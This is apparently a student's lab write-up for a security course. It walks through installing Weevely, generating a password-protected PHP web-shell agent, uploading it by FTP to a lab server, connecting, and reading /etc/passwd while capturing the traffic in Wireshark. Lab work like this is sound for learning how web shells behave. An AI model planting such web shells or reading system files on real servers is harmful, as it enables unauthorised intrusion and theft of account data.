# Class Activity 8.1 - Weevely

* to look at an example of a traditional webshell, we will setup a wireshark capture

* using the php shell from last lab, cat /etc/passwd

<img width="956" height="890" alt="image" src="https://github.com/user-attachments/assets/7dc10d8d-dbe2-4c36-b427-2725fc2f5a46" />

* using this [guide](https://medium.com/@hackmyth24/fixing-weevely-on-kali-linux-python-3-13-complete-guide-d3c76ddd476d), setup weevely on pippin

* from within week8:
```
sudo mkdir /opt/weevely
sudo chown champuser:champuser /opt/weevely
cp -r /usr/share/weevely /opt/weevely/weevely-src
```

```
cd /opt/weevely
python3 -m venv .venv
source .venv/bin/activate
pip install mako pyyaml PySocks python-dateutil telnetlib3 setuptools prettytable
echo "import telnetlib3 as telnetlib" > .venv/lib/python3.13/site-packages/telnetlib.py
sudo nano /usr/local/bin/weevely-fixed
```

* in the file add
```
#!/bin/bash
source /opt/weevely/.venv/bin/activate
python -W ignore /opt/weevely/weevely-src/weevely.py "$@"
```

<img width="564" height="154" alt="image" src="https://github.com/user-attachments/assets/30625c2c-3332-4f2e-b640-c4ec68e4ce12" />

```
sudo chmod +x /usr/local/bin/weevely-fixed
```

* create an agent

```
weevely generate 1Tookie nydia.php
```

* from FTP like the previous lab

* connect using 

```
ftp 10.0.5.25
```

* check working local directory

<img width="117" height="57" alt="image" src="https://github.com/user-attachments/assets/2f0a3db2-f3a3-4b24-85b9-09506a7a770b" />

* transfer the file

`put nydia.php /upload/nydia.php`

<img width="479" height="125" alt="image" src="https://github.com/user-attachments/assets/06c179d7-efd8-4f8b-bd2e-a8c0f4bbf400" />

* from command prompt

```
weevely-fixed http://10.0.5.25/upload/nydia.php 1Tookie
```

* then `whoami` and `id`

<img width="570" height="278" alt="image" src="https://github.com/user-attachments/assets/eb8a8346-8b2a-406d-aeb1-5c4ca9665591" />


* start a wireshark capture and cat /etc/passwd on weevely

<img width="834" height="512" alt="image" src="https://github.com/user-attachments/assets/f5c7d5ad-3cdd-49d0-8c69-518418c68ae8" />


# Class Activity 8.2 - Reverse Web Shells